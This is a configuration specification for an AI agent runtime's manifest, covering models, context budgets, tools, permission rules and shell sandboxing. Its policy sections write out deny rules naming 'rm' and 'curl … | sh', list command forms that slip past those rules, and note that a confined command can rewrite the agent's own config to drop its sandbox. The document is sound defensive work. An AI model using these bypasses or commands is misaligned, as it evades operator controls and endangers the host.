# Manifest specification

`agent.yaml` is the single configuration contract. Everything about an agent is either in
this file or referenced from it.

Two equal construction paths:

```bash
dispach run ./agent.yaml
```

```ts
import { Runtime, defineAgent } from "@dispach/core"
const runtime = await Runtime.create({ agents: [defineAgent({ /* same shape */ })] })
```

The YAML path parses into exactly the object the TS builder produces. There is no
YAML-only feature and no TS-only feature.

The TypeScript path is in-process and available from a repository checkout only: `@dispach/core` is a
private workspace package and is not published to npm. The published `dispach` package carries the
binary and, at `dispach/client` (also its `.` export) and `dispach/wire`, a typed HTTP client. An
application using it talks to a running server over HTTP rather than embedding the runtime.

---

## Full example

```yaml
apiVersion: dispach/v1
id: assistant
name: Moeen's Assistant

model:
  main:
    id: qwen3-8b-instruct
    baseUrl: https://api.example.com/v1
    apiKeyEnv: MODEL_API_KEY
    temperature: 0.3
  selector:
    id: qwen3-1.7b-instruct
    baseUrl: https://api.example.com/v1
    apiKeyEnv: MODEL_API_KEY
  compactor: { $ref: model.selector }

context:
  window: 32768
  reserveOutput: 4096
  observationMaxTokens: 2000          # optional; absent = a quarter of the window, 2,000–32,000
  workspace: ./workspace
  static:
    - AGENTS.md
    - POLICY.md
  volatile:
    - USER.md
    - MEMORY.md
  reminder: REMINDER.md
  thresholds:
    snip: 0.60
    micro: 0.70
    collapse: 0.80
    reset: 0.88
    trim: 0.95

tools:
  dialect: nlt                        # the schema default; `init` writes native for a model known to call tools natively
  providers:
    composio:
      apiKeyEnv: COMPOSIO_API_KEY
      userId: me
  budget:
    max: 24
    reserveWrite: 6
  pinned:
    - GMAIL_FETCH_EMAILS
    - GMAIL_SEND_EMAIL
    - GOOGLECALENDAR_LIST_EVENTS
    - GOOGLECALENDAR_CREATE_EVENT
  search:
    enabled: false
  # Pinned tools kept out of the request until a conversation needs them (decision 18.2).
  groups:
    calendar:
      description: the person's Google Calendar
      tools: [GOOGLECALENDAR_LIST_EVENTS, GOOGLECALENDAR_CREATE_EVENT]
      keywords: [calendar, meeting, schedule, event]
  local:
    - memory_write
    - artifact_read

phases:
  default:
    allow: ["*"]

skills:
  dir: ./skills
  maxActive: 1
  threshold: 0.35

memory:
  retriever: fts5
  dir: ./memory
  maxActive: 5

channels:
  - type: telegram
    id: tg
    mode: longpoll
    tokenEnv: TELEGRAM_BOT_TOKEN
    allowFrom: ["@moeen"]

delivery:
  default: tg

schedules:
  - id: morning-brief
    kind: cron
    expr: "0 8 * * *"
    task: "Summarise today's calendar and unread email."
    deliver: { channel: tg, to: "@moeen" }
    session: isolated

plugins:
  - "@dispach/channel-telegram"
  - "@dispach/tools-composio"
  - spec: "./plugins/custom-metrics"
    config: { endpoint: "http://localhost:9090" }

limits:
  maxSteps: 40
  noProgress:
    identicalCalls: 3
  turnTimeoutMs: 1800000
  toolTimeoutMs: 120000

server:
  enabled: true
  port: 7420
  tokenEnv: DISPACH_API_TOKEN
  allowedOrigins: []
  allowedHosts: []
```

---

## Field reference

### Top level

| Field | Type | Required | Notes |
| --- | --- | --- | --- |
| `apiVersion` | `"dispach/v1"` | yes | Refused if unknown. Never silently upgraded. |
| `id` | string | yes | Slug. Unique within a runtime. Used in session keys and API paths. May not start with `~`, which keys a shared memory scope. |
| `name` | string | no | Display only. |
| `description` | string | no | What the agent is for, one line, at most 200 characters (since 0.2.2). Shown beside it to the agents that may ask it (`ask_agent`), in `GET /v1/agents` and in the console. `init` writes the "what is it for" answer; `config_set` may change it. |
| `extends` | string | no | Path to a base manifest. Shallow merge, arrays replace. |

### `model`

`main` is required; `selector` and `compactor` fall back to `main`, and `subagent`, when declared, is
the default role for a sub-agent (see `subagents`). Beyond those, any key under `model:` is a **custom
role** a schedule may name with `role:` (as may a channel, a sub-agent or an API message). A role
nothing references is warned about, because that is also what a misspelled `compactor` looks like.

`vision`, when declared and its model reads images, reads them for a role that cannot (decision 19.3):
an image sent to a blind role, through the API or a channel, is described by `vision` (one call per
image, each with its own `model.result`) and the turn runs on text with `[Image <n>: …]` in front of
the input. Without it, or if a description fails, the message is refused as before (`model_no_vision`).

`compactor` writes the compaction digests. `selector` is accepted and not yet used: it was reserved for a
cheap tool-selection model, and nothing in this release calls it unless a schedule, channel or
sub-agent names it with `role:`, as it would any custom role.

| Field | Type | Notes |
| --- | --- | --- |
| `id` | string | Sent verbatim as the `model` parameter. |
| `api` | string | Which transport speaks to the model. **Omitted, `chat-completions`**, so every manifest written before this field existed is unchanged. `bedrock-converse` is AWS Bedrock. `anthropic-messages` is Anthropic's native Messages API with prompt caching (decision 17.1): `baseUrl` is optional and defaults to `https://api.anthropic.com/v1`, and an omitted `apiKeyEnv` means `ANTHROPIC_API_KEY`. `openai-responses` is OpenAI's Responses API (decision 18.3): `options: { auth: openai }` spends the signed-in person's ChatGPT plan (`auth openai login`; optional `options.account` picks one by email; `auth: chatgpt` is the same value under its older name, decision 21.7), otherwise the key in `apiKeyEnv`, default `OPENAI_API_KEY`. On the plan, `temperature` and `topP` are not sent and warn at load. An unknown value refuses the load, naming the registered transports. |
| `options` | map | Transport settings, checked by that transport at load. `bedrock-converse` takes `region` and an optional `profile`; with `apiKeyEnv` or `credential` it authenticates with that Bedrock API key (`AWS_BEARER_TOKEN_BEDROCK`) instead of the AWS credential chain (decision 21.4). Never a credential. |
| `baseUrl` | string | **Required for `chat-completions`** and ignored by a transport that addresses its endpoint another way. Must end at the version segment, e.g. `.../v1`. Requests go to `{baseUrl}/chat/completions`, so a URL pasted from a provider's docs **with** that path is refused: by the wizard, by the loader, and by a comment in the generated file. Any OpenAI-compatible endpoint works and there is no provider branch in the transport; `init --provider` offers every provider in the models.dev catalogue with its URL filled in (`--preset` is the old name), and `custom` is a first-class answer rather than a fight with the nearest one. `--provider anthropic` writes `api: anthropic-messages` and `--provider amazon-bedrock --region <aws-region>` writes `api` and `options` instead of a URL. |
| `apiKeyEnv` | string | **Name of the env var**, never the key itself. A literal key in the manifest fails validation. **Omit it entirely for an endpoint that needs no key** (a local Ollama), and the provider then sends no `authorization` header at all. Absent and empty are different things: absent is a keyless endpoint, and a named variable that is unset fails the load. |
| `credential` | string | A key saved on this machine with `auth add <provider>` or an `auth … login`, by name: `openrouter`, or `openrouter@work` for a second one (decision 21.5). The name is all the manifest holds. The key is read from `<stateDir>/credentials/<name>.json` at load, which is a disk read and not network. `openai` is the file the ChatGPT sign-in shares. A missing one refuses the load, naming `auth list`, and so does a role that sets both this and `apiKeyEnv`. A fallback takes its own. Only hosts the CLI started read saved credentials: an embedder's runtime is given no store and refuses it with a hint to use `apiKeyEnv`. |
| `temperature`, `topP` | number | Optional passthrough. |
| `maxTokens` | number | The cap on what the endpoint may generate. **Omitted from the request entirely when unset**, and not derived from `reserveOutput`, which answers a different question. Bounded by `capabilities.maxOutput` and by the window. |
| `reasoningEffort` | `none \| minimal \| low \| medium \| high \| xhigh \| max` | Sent as OpenAI's `reasoning_effort` over chat-completions; omitted entirely when unset. Under `bedrock-converse` it is mapped per model (since 0.2.0): Claude 4.7 and later take adaptive thinking with that effort (`minimal` is `low`), and `none` is the model's own off switch (`disabled`, Sonnet 5.5's `between_tools`), or low effort on Opus 5.5, Fable and Mythos, which cannot turn thinking off (a load warning says so); Claude 4.6 and older take a thinking budget (`xhigh` and `max` are `high`); `openai.*` models take `reasoning: {effort}` (a top-level `reasoning_effort` is refused there). Claude 4.7 and later are sent no `temperature` or `topP`, which they refuse, and the load warns when either is set. Worth setting to `none` on a reasoning model doing short, well-specified work. Measured on `qwen3.5:9b`, six simultaneous rules with reasoning on burned 2,000 output tokens in 104 s and returned **empty content**, while `none` answered correctly in 2.1 s. It is the other half of the `reserveOutput` lever. Not universally honoured, and an endpoint that ignores it is silent about it. |
| `headers` | map | Extra headers. Values may use `${ENV_VAR}`. |
| `streamUsage` | bool | Ask for token usage in a streamed response. **On by default**; set `false` to stop asking. |
| `capabilities` | object | Override the shipped registry. See below. |
| `fallbacks` | list of roles | Tried in order when this role's model fails in a way that is the endpoint's: unreachable, a 5xx, or 408/429 once its retries are spent. Also, at once and without retries, when the account cannot pay: a 402, or Anthropic's empty-balance 400 or spend-cap 429 (decision 17.2). Only before the first chunk. **Never on another 4xx, and never on a 403**, which an embedder may use as its budget stop. Each entry is a whole role (`id`, `api`, `baseUrl` or `options`, `apiKeyEnv`), so a fallback can be another provider. The primary's capabilities, dialect and window govern the turn; a smaller fallback is a warning. The answering model is reported in `model.fallback` and billed under its own id. |

`streamUsage` sends `stream_options: {include_usage: true}`, which is an OpenAI extension rather than
part of `/chat/completions`, so an endpoint that does not know it may reject the whole request. It was
once opt-in for that reason; portability is now kept a different way: a 400 whose body
names `stream_options` is retried **once** without the field, remembered for the life of the provider,
and reported as an `agent.warning`. The downgrade does not consume a retry attempt.

It is on by default because the compaction ladder runs on a corrected estimate. `prompt_tokens` is the
anchor that corrects it, and `estimateTokens` is measured at **16–20% low** on observation-heavy
prompts (the ones that need compacting), so without usage the correction never leaves 1.0 and
`context.pressure` reports `source: "estimated"` forever. Measured against Ollama on 2026-08-13: it
reports no usage at all without this; with it, `prompt_tokens` and `completion_tokens` arrive as they do
from a hosted endpoint. See `evals/budget/README.md` for the figures.

`$ref: model.selector` reuses another role's definition without repetition.

#### `model.*.capabilities`

Only override when the shipped registry is wrong for your endpoint.

```yaml
capabilities:
  nativeTools: false
  strictSchema: false
  thinking: none          # none | anthropic | openai | deepseek
  promptCache: none       # none | anthropic | openai | bedrock
  parallelToolCalls: false
  contextWindow: 32768
  maxOutput: 4096
  vision: false           # reads images sent with a message; absent is false (since 0.2.0)
  promptStyle:            # workspace rendering. Every field optional and merged individually
    delimiters: plain     # xml | markdown | plain
    intensity: emphatic   # emphatic | neutral | soft
    examplesIn: system    # system | user; user moves example blocks to a user message (slot 3)
    skillsIn: system      # system | user; the role the active skill block (slot 5) is sent as
```

Capabilities never change the tool dialect. What each one changes:

| Capability | What it changes |
| --- | --- |
| `nativeTools` | `tools.dialect: native` is refused at load when it is false; under a native primary, `validate` warns about a fallback without it. |
| `thinking` | Whether reasoning is replayed with tool results (table below). |
| `promptCache` | On `anthropic-messages` and `bedrock-converse`, `none` stops the cache directives the transport would otherwise send; unset, the transport supplies its own value. On `chat-completions` it is reported by `validate` and changes nothing sent. |
| `contextWindow` | Used as `context.window` when that is unset, which sizes the whole prompt budget. |
| `maxOutput` | Caps a configured `maxTokens`. |
| `vision` | A message carrying images is refused for a role without it. |
| `promptStyle` | How workspace files are rendered (below). |
| `strictSchema`, `parallelToolCalls` | Reported only (`validate`, the API, the console). The runtime does not act on either in this release. |

`promptStyle` is **derived from the model id** and each field is merged individually over that
default, so setting `intensity` alone does not silently pin the other three to whatever they were
the day the manifest was written. It is derived rather than tabulated because the capability
registry's patterns cannot express it: `qwen3.5*` matches a 9B and a 72B, which want opposite
`intensity` values, and size, the thing that predicts the inversion, is in the id.

`promptStyle` exists because published prompting guidance is written for frontier models and a
significant fraction of it inverts at 3–8B. Anthropic advises removing emphatic phrasing because
current models overtrigger on it; a 7B model needs that emphasis. Anthropic recommends XML
delimiters, having trained Claude on them; cross-model work finds a 22–37% token penalty for
structured formats with no reliable accuracy gain. Authors write one file and the runtime renders it
per model. What getting this wrong costs, measured from the other direction, is
decision 4.19: a single placeholder read as metasyntax by large models and as instruction by a 9B model
moved a benchmark 65 points. The `intensity` default for small models is itself measured: the one
emphatic framing line moves qwen3.5:9b's all-6-rules compliance +20pp with no effect on
deepseek-chat (`evals/prompt-style/`). Full rationale in `07-SPEC-WORKSPACE.md`.

`thinking` says what the loop must *do* with reasoning, and the non-`none` cases disagree:

| Value | Reasoning arrives as | Replayed with tool results |
| --- | --- | --- |
| `none` | not exposed | n/a |
| `anthropic` | separate thinking blocks | **required**: omitting it degrades multi-step reasoning silently |
| `openai` | server-side, opaque | nothing to replay |
| `deepseek` | `reasoning_content`, beside `content` | **no**: sending it back is accepted but buys nothing |

`deepseek` carries a second consequence, and it is the one that actually bites: **reasoning
tokens are billed against the output budget.** A `max_tokens` too small to cover the model's
thinking returns empty content with `finish_reason: "length"`. Measured against
`deepseek-v4-pro` on 2026-08-12: `max_tokens: 16` produced 16 reasoning tokens and no reply.
**`max_tokens` is sent only when `model.<role>.maxTokens` is set.** It is not derived from
`reserveOutput`, and wiring the two together is the mistake this note exists to prevent:
`reserveOutput` decides how much of the window the *prompt* may use, and using it as an output cap
turns a budgeting figure into a hard truncation that lands on the model's thinking. `qwen3.5:9b`
returned empty content against an 8,192 cap nobody had chosen. Left unset, the endpoint applies its
own default. The runtime reports the empty-at-`length` case as a failed turn rather than an empty
success, and names whether the limit was yours or the endpoint's.

`promptCache: none` means there are no breakpoints for the runtime to place. It does not mean
the provider caches nothing: DeepSeek caches context automatically server-side and reports
`prompt_cache_hit_tokens` on every response.

### `context`

| Field | Default | Notes |
| --- | --- | --- |
| `window` | from capabilities | Total token budget. |
| `reserveOutput` | 4096 | How much of the window to keep free for the reply, so the prompt cannot crowd it out. A **prompt-budget** number: it never becomes `max_tokens`. |
| `observationMaxTokens` | a quarter of the window, 2,000–32,000 | Above this a single tool observation is trimmed to head+tail with an artifact pointer. Absent, it is sized from the resolved window (0.2.0; a flat 2,000 cut an 11k file in the middle on a 1M-window model, where the answer was). Set it to pin a number. |
| `modelIdentity` | `shown` | `hidden` keeps the agent from seeing which model it runs on. The prompt's settings summary keeps the dialect and window and drops the model id. `config_read` shows `(hidden by the operator)` for `model.<role>` (fallbacks too) `id`, `api`, `baseUrl`, `options` and `apiKeyEnv`, and `media.<section>` `provider`, `model`, `baseUrl`, `options` and `apiKeyEnv`, whether read whole or by path; every other setting, model tuning included, stays readable and settable. Person-only: `config_set` refuses it. Events and the HTTP API keep the real ids. Not covered: `file_read` or `exec` on `agent.yaml`, and an error text that names the model. |
| `files` | `[]` | **Deprecated.** Alias for `static`, warning at load and naming the replacement. Keeps resolving against the *manifest* directory rather than `workspace`, which is what makes it an alias rather than a rename. Setting both `files` and `static` is a load failure, not a merge. |
| `thresholds` | `snip .60 · micro .70 · collapse .80 · reset .88 · trim .95` | Compaction ladder trigger fractions **of the prompt budget**: `window` minus `reserveOutput`, not the whole window. Measured against the window, a large reserve lets `assembleContext`'s oldest-first trim run while the ladder still reports mild pressure, which is the common case on a reasoning model. Must be strictly ascending **in stage order** and within `(0, 1)`; validated. The stage order is `snip → micro → collapse → reset → trim`, ordered by how much information each rung destroys rather than how many bytes it frees: `snip` and `micro` leave an `artifact_read` pointer, `collapse` and `reset` leave the meaning as a digest, `trim` leaves nothing. So `trim` is last despite freeing the most, and it is the fallback for the case where a digest would have grown the prompt and the no-growth guard refused it. A manifest ordered for the pre-reorder ladder (`trim` first) is refused by name, with the rewrite in the hint. |

#### Workspace

> Governed by `07-SPEC-WORKSPACE.md`, which supersedes the flat `files` list: an ordered array
> cannot say which files are cache-stable versus volatile, which sit after the conversation
> history, or which the agent may write to, and each of those has a measured cost when got wrong.
> Implemented in full.

| Field | Default | Notes |
| --- | --- | --- |
| `workspace` | `./workspace` | Directory the tier lists resolve against. Relative to the manifest. |
| `static` | `[]` | Tier 0, slot 0. Cache-stable, read-only, before breakpoint A. |
| `volatile` | `[]` | Tier 1, slot 4. Agent-writable, **after** breakpoint A so a write does not invalidate the cached prefix. The **only** writable tier: a `static` or `reminder` file declaring `editable` is refused, not downgraded. |
| `reminder` | none | Tier 2, slot 9. Injected after the conversation history, before the current input. |
| `budgets` | `{static: 2000, volatile: 3500, reminder: 500, total: 6000}` | Hard caps, measured on the *stripped* text. Over budget **fails the load naming the file**, never silent truncation. A ceiling, not a target: everything inside it is paid every turn. |
| `rules` | `{perRuleSuccess: 0.90, reliabilityTarget: 0.80, onExceed: fail}` | Imperative-count guard across static + reminder. At 0.90 a 0.80 target permits two rules, not four. The count is a heuristic and reports every line it counted; `onExceed: warn` is the escape. The file named by `soul.file` counts only its `<rules>` blocks; see `07-SPEC-WORKSPACE.md`. |
| `soul` | none | Capability-gated long-form identity: `file`, `requires` (`contextWindow` comparator, `class: frontier \| small` derived from the model id by size), `onUnmet: distill \| omit \| fail` (default `distill`), and `distilled`, the hand-edited compact file. `distilled` is needed only when `onUnmet` is `distill` and the resolved model fails `requires`: the agent then fails to load without it. With `requires` met, or under `omit` or `fail`, it is never read. The selected file loads first in the static tier as the identity document; listing a second identity file ships two identities. Operations (`AGENTS.md`) coexist with it. |
| `compactionNotice` | on | No schema default: unset is on. Runtime-generated line telling the model context compacts automatically, so it does not wrap up work early on budget grounds. Rendered into the configuration block (slot 2) and naming `artifact_read` when the agent has that tool; `false` leaves it out. |

Per-file frontmatter (`tier`, `editable`, `budget`, `eviction`) is stripped before injection, along
with HTML comments, so authoring guidance in a template costs nothing at runtime. A file whose
frontmatter `tier` disagrees with the list that named it fails the load rather than being resolved
in either direction.

A `knowledge` section sits alongside `skills` at the top level, and is Tier 3: retrieved, never
pinned, so it has no share of the workspace budgets:

| Field | Default | Notes |
| --- | --- | --- |
| `knowledge.dir` | none | Directory of keyword-gated knowledge files. Resolves against the manifest; a missing directory fails the load. |
| `knowledge.maxActive` | 2 | Entries activated in one turn. |
| `knowledge.budget` | 600 | Total across activated entries. An entry alone exceeding it fails the load: it could never activate. |

Each knowledge file declares `keywords:` (required, non-empty) in its frontmatter; matching is
case-insensitive and whole-word against the current input. See `07-SPEC-WORKSPACE.md`.

### `tools`

| Field | Default | Notes |
| --- | --- | --- |
| `dialect` | `nlt` | `nlt` or `native`. Config only, never auto-detected. The schema default stays `nlt`, so a manifest that omits the field behaves as it always did; `init` writes `native` where the capability registry knows the model calls tools natively and `nlt` otherwise (decision 14.125), as a literal, so a later model change does not move it. `native` is refused at load when the resolved model has `capabilities.nativeTools: false`, and when any resolved slug falls outside a native function name's `[A-Za-z0-9_-]{1,64}`. |
| `providers` | `{}` | Map of provider id → that provider's own config: `system`, `web`, `composio`, or anything the embedder registered. Several at once. Each block is validated by its provider, which **refuses an unknown key** rather than ignoring it. Secrets are env var *names*. **Naming an unregistered id is a warning, not a load failure** (0.1.3): a provider is an optional capability and is most often one a plugin registers, so refusing here turned one broken plugin into an agent that could not start. It is named by `agent.warnings`, and the pinned slugs it would have supplied are named separately as unresolved, so a reader gets the cause *and* the cost, which is what the old refusal was protecting. |
| `provider` | none | **Deprecated alias** for a single `providers` entry. Still loads, with a `tools_provider_deprecated` warning naming the rewrite. Setting it *and* `providers` is a load failure, not a merge. |
| `providerConfig` | `{}` | Goes with `provider`. Non-empty with no `provider` to apply it to earns `tools_provider_config_orphaned`. |
| `budget.max` | 24 | Hard cap on catalogue size. |
| `budget.reserveWrite` | 6 | Slots held for mutating tools so reads cannot starve writes. |
| `pinned` | `[]` | Slugs resolved at load. **An unknown slug is a warning and the tool is absent** (0.1.3), with the slug and provider named, unless a provider claims it with `explainUnresolved()`, which is consulted only once a slug is missing after *every* provider has answered. Warned rather than refused because the commonest cause is a missing *credential*, not a typo; `available()` is what tells the model it was not given a tool its manifest asks for. A cold Composio cache reports itself and names the warm command; the generic nearest-match message would blame correct slugs. |
| `search.enabled` | false | Reserved. `true` is refused at load (`not_implemented_yet`): runtime tool search stays off by design, because search-then-execute is two-hop reasoning and small models fail it. Pin the tools instead. |
| `local` | `[]` | Built-in tools: `artifact_read`, `memory_write`, `memory_forget`, `now`. `phase_set` is not listed here: the runtime registers it when more than one phase is declared. `handoff` is registered by `team`. `artifact_read` follows the pointer compaction leaves behind, so an agent with compaction enabled and this tool unpinned can see that detail was removed and cannot retrieve it. |
| `policy.mode` | `allow` | What happens to a call no rule mentions, read-only tools included. `allow` because **pinning is the primary authorization**: an agent has only the tools its manifest pinned. `ask` on an unattended turn (a channel, a schedule, a stand-in, a piped `run`; decision 21.23) means `onNoApprover` answers it at once, so a schedule would do nothing. `init --system full` writes `ask` unless `--approvals allow` (decision 21.26), with an allow list naming every pinned tool except `exec` and `memory_forget`, the runtime's `tools_load` and `submit_artifact`, and `exec(<cmd>:*)` for read-only commands (`ls`, `cat`, `grep`, …; no git command, decision 21.61). |
| `policy.allow` / `policy.deny` | `[]` | `Tool` or `Tool(pattern)`. Evaluated **deny → allow, first match, specificity never reorders**, so a deny carries no exceptions. A rule naming a primary content field (`exec(command:…)`) is refused: a compound command defeats it. A compound command (`&&`, `\|\|`, `;`, `\|`, `&`) is allowed when every part is covered, by one rule or each by some rule (21.28). **A pattern never covers a part that redirects output or substitutes a command** (`>`, `>>`, `$(…)`, backticks, `<(…)`; a redirect to `/dev/null` and `2>&1` excepted), because the first words no longer say what it does (21.25); a bare `exec` still covers it, and a deny pattern still matches it. "Yes, don't ask again" in `run` appends `Tool(<prefix>:*)` here (21.24). |
| `policy.onNoApprover` | `deny` | What `ask` means with nobody to ask: a schedule, a pipe, a channel. `deny` or `allow` settle it at once. `wait` keeps the approver on channel, schedule and stand-in turns, so they wait for an answer from another client (the console, the API) as they did before 0.5.0; with no approver at all it refuses as `deny` does (decision 21.63). |
| `untrusted.onMutate` | `refuse` | What to do when untrusted content is in the turn and a mutating tool is requested: `refuse \| confirm \| allow`. A tainted mutating call needs **explicit** authorization (a matching `policy.allow` rule or a live approval); `mode: allow` is the absence of a rule, not one. `confirm` asks when an approver is reachable and refuses when none is. `init` writes `confirm` for an agent that asks (21.26): its own `exec` output taints the turn, and `refuse` would refuse the second command rather than ask about it. |
| `eventDetail` | `none` | Since 0.2.0. `redacted` adds the call's arguments to `tool.call` and the first 2 KB of its output to `tool.result`. Values under credential-named keys (`token`, `password`, `apiKey`, …) and the values of secret-named environment variables (`*_KEY`, `*_TOKEN`, …) are replaced with `[redacted]` wherever they appear. That is a floor, not a guarantee: a secret the agent was told in conversation is in neither list. Settable by a person over `PATCH /config`, not by the agent. |

**Configuring a remote provider and pinning nothing from it is a valid, startable agent.** A remote
provider resolves from an on-disk cache during boot, where hard rule 4 permits no network call, so
its app tools become available only after their schemas are cached. Pinning such a slug *before*
that is a load warning naming the slug and the warm command, and the tool is absent until the cache
is warm. Listing the provider beside one whose tools are local costs nothing: the cold-cache warning is
raised for a slug nobody resolved, never for the provider merely being present.

**Composio's three meta tools are the exception, and resolve with no cache and no request.**
`composio_search` finds the tools for a task in plain English and writes their real schemas to the
cache; `composio_connect` returns the sign-in link for an account; `composio_workbench` runs Python
in a Composio-hosted sandbox. `init --composio connected` pins the first two and adds
`composio_connect` to `policy.allow`; without that rule the first search taints the turn and the
connect that must follow it has no authorisation to point at.

The workbench is never generated. It runs code somewhere no `tools.policy` rule can reach, which is
a broader grant than `exec`; pin it by hand or not at all.

A slug found by `composio_search` is *pinned*, not executed: the model writes it into
`tools.pinned` with `config_set` and it is an ordinary tool on the next start. There is deliberately
no tool that executes an arbitrary discovered slug: that would make every Composio task two-hop, the
shape small models fail, which is what fixing the catalogue at load exists to avoid.

**A tool that is both `mutating` and `untrusted` is once-per-turn unless a `policy.allow` rule names
it**, and the load says so (`tool_gated_after_first_use`). `exec` is the whole class: its own first
call taints the turn, and the second then has no authorization to point at. This is the gate working,
but it is invisible until a half-finished turn stops, so it is a warning at boot rather than a
surprise mid-turn. It is a warning and not a failure because "run one command and report back" is a
legitimate shape for an agent, and nothing can tell that apart from an oversight. A `deny` rule does
not clear it: `deny` authorizes nothing.

### The `system` provider

Shell execution, from `@dispach/tools-system`. Registered by the `dispach` binary; a manifest
still has to select it and pin the tool, because availability and grant are separate.

```yaml
tools:
  providers:
    system: {}
  pinned: [exec]
  policy:
    allow: ["exec"]                    # or narrower: "exec(git *)", "exec(npm test:*)"
    deny:  ["exec(rm *)", "exec(curl *)"]
```

**A `deny` rule sees through the common ways to write a command** (21.57). Each command in a line is
also read with quotes and backslashes, `VAR=value`, its folder (`/bin/rm`), shell keywords and launchers
with their options (`sudo`, `doas`, `env`, `xargs`, `timeout`, `nice`, `time`, `nohup`, `exec`,
`command`, `stdbuf` and similar) taken off one layer at a time, and the inside of `sh -c`, `eval`,
`env -S`, `$(...)`, backticks, `<(...)`, `find -exec` and `fd -x` is read as a command of its own. So
`exec(rm *)` refuses `sudo env A=1 /bin/rm x`, and `exec(sudo *)` refuses it too. Quotes decide where a
command ends: a `|` or `;` inside single quotes starts nothing, so `grep 'a|rm' notes` is not refused,
while `$(...)` and backticks inside double quotes still run. `\` at the end of a line joins the next. An
`allow` rule gets none of this: `exec(ls:*)` does not cover `sudo ls`.

Still best effort for a shell. Not seen through: `su -c`, `ssh`, `docker exec`, `npx`, `python -c`,
`echo 'rm x' | sh`, a program name held in a variable or produced by `$(which rm)`, options before a
`git`, `kubectl`, `docker` or `terraform` subcommand (write `exec(git *push *)`), and other ways to
delete such as `find -delete` or `unlink`. `confine` is the boundary; a rule is not.

A deny rule on a path tool matches the same file however it is written: `./`, `..`, `//`, a closing
slash, `~`, relative to the agent's directory or its `workspace/`, or absolute. A pattern that matches
the folder in front of every file (`/*`, `/srv/*`, `*work*`) is compared only with the path as written,
and a name beginning `../` counts only for a rule that itself begins with `..`. A path, a URL or a
search pattern is matched whole as well as in pieces, so `file_write(R&D/*)` works. `\*` in a deny
rule is a real star. Rules do not follow links; under `confine` the runtime does that (below).

**A `deny` rule that no call can match refuses the load too** (21.53), with the same code. A separator
inside an `exec` deny rule is the case left: the command is cut there first, so `exec(curl * | sh)`
matches nothing; write one rule per command, `exec(curl *)`. `2>&1` holds an `&`, so
`exec(make test 2>&1)` is written `exec(make test *)`. In `allow` such a rule only makes the call ask,
and it loads.

**A rule that cannot be read refuses the load** (`policy_rule_unreadable`), in `allow` and in `deny`
alike, with the list, the rule, the reason and the form to write instead. Such a rule used to be skipped
in silence, so `deny: ["exec(command:rm *)"]` denied nothing. Three things make a rule unreadable: it is
not `Tool` or `Tool(pattern)`; its pattern is empty (`exec()`); or it names, in any case, the argument
the pattern matches already (`command`, `path`, `file_path`, `url`, `content`, and outside `exec` also
`pattern`, `query`, `peer`, `member`, `toolkit`): write `exec(rm *)`. A tool name holds letters, digits,
`_`, `-` and dots, so a skill's script is named in full and without a pattern: `skill.pdf-tools.extract`.
`run`, `serve`, `validate`, creating an agent, `config set`, `config_set`, `PATCH /config` and "don't ask
again" all make the same check, and an edit that fails it writes nothing. When `allow` and `deny` both
hold a bad rule, fix the file by hand: an edit of one is refused for the other. A bare `serve` skips the
one agent and names it, and serves the others.

**An allow pattern does not cover a command that does more than its first words say**, so the call gets
what `mode` says instead. That is an output redirect, a substituted command, and an option that writes a
file or starts a program, quoted or not: `sort -o`, `tree -o`, `git diff --output`, `git grep -O`, `rg
--pre` and `--hostname-bin`, `find -exec`, `fd -x`, `sed -i` and any script not known to only read, awk's
`system()`, `@include` and `-f`, `tar -I` and `--to-command`, `curl -o` and `-w '%output{x}'`, a second
file to `uniq`, a `date` that sets the clock. A rule for `env` or `xargs` covers the program they start
only when it names that program: `exec(xargs:*)` and `exec(xargs -n1:*)` do not cover `xargs -n1 rm`, and
`exec(xargs grep:*)` covers `xargs grep -l x`. What `xargs` reads from its input is never checked. The
list is in `packages/core/src/tools/policy.ts` and is a list, not a model of every program. Deny rules
are not affected, and the bare `exec` covers everything.

Eight tools: `exec`, `file_read`, `file_write`, `file_edit`, `glob`, `grep`, `config_read`,
`config_set`. `dispach init --system none|read|write|full` generates a working set and its
permission rules; `write` is files **without** a shell, which is the only configuration in which
"confined to the workspace" is a true statement (see below).

`tools.providers.system` accepts `writeRoots` (extra writable directories) and `protect` (extra
refused paths). Both widen their respective set; nothing narrows either.

`tools.providers.system.confineReads: true` (since 0.2.0) confines `file_read`, `glob` and `grep`
to the same roots as writes: the agent's directory (its `workspace/` when there is one) and its
`writeRoots`, compared on real paths, so a symlink pointing out of the workspace is refused too. Off,
the default, a read may go anywhere except a secret, as before. In a silo shared by several agents
that means one agent can read another's `MEMORY.md`, and this setting is what prevents it. The
refusal is `file_read_outside_root`. `exec` is not bound by it, as it is not bound by any root, and
`config_set` cannot set it.

`tools.providers.system.env` (since 0.2.0) decides what `exec` and a skill's scripts see of the
environment: `inherit` (the default, and every agent before it), `scrub` (`PATH`, `HOME`, `USER`,
`LOGNAME`, `SHELL`, `LANG`, `LANGUAGE`, `LC_*`, `TZ`, `TERM`, `TMPDIR` and nothing else), or a list of
names, which scrubs and passes those too. It is the agent's containment, so `config_set` refuses it by
path and nested in a `tools.providers` value. It cannot stop a command reading the runtime's own
`/proc/<pid>/environ`, since both run as one user: pass secrets as files (`X_FILE`, which the CLI
reads into `X` at start without putting the value in the process's environment block) or mount `/proc`
with `hidepid=2`.

`tools.providers.system.confine` (since 0.2.6) runs every `exec` and skill script inside a sandbox:
`agent` gives a command the agent's directory and its `writeRoots`, `workspace` (since 0.2.7) only the
workspace, the agent's private `.tmp` and its writeRoots, with `skills/` readable, so the agent's
`.env` and `agent.yaml` are out of reach. `agent` keeps a command away from the rest of the machine, not from other
agents in one runtime: a command can edit the agent's own `agent.yaml`, `.env` and plugins, and the
next load acts on them, so it can drop `confine` or add a write root (21.58). Where agents that must
not reach each other share a runtime, use `workspace`. Either one also confines reads as `confineReads` does and scrubs the
environment unless `env` lists names. On Linux a command reads nothing else but the system's folders
(`/usr`, `/etc`, `/proc` and the like); on macOS the home folder and the folder holding the agents are
closed, the agent's own roots excepted. `.git/config` stays writable; `.git/hooks` and the shell's
startup files do not where sandhold runs. Output too long to show is kept in the runtime's state folder
(`~/.dispach/output`, or under `DISPACH_HOME`), in a folder the agent can read and not write, and no
other agent can read (21.52, 21.64). So keep that folder out of `writeRoots`: where sandhold cannot keep that folder closed, as in a default Docker
container, it refuses every command, and without sandhold the folder is open to a command, with no
warning. Where nothing can confine, a confined command is refused
(`exec_confine_unavailable`), never run unconfined.

**Under `confine` the runtime follows a link a command could have made only to another place commands
can write** (21.55). Those places are the agent's directory (`agent`) or `workspace/` and `.tmp`
(`workspace`), plus `writeRoots`. Any other link was made by a person and is followed as before, so
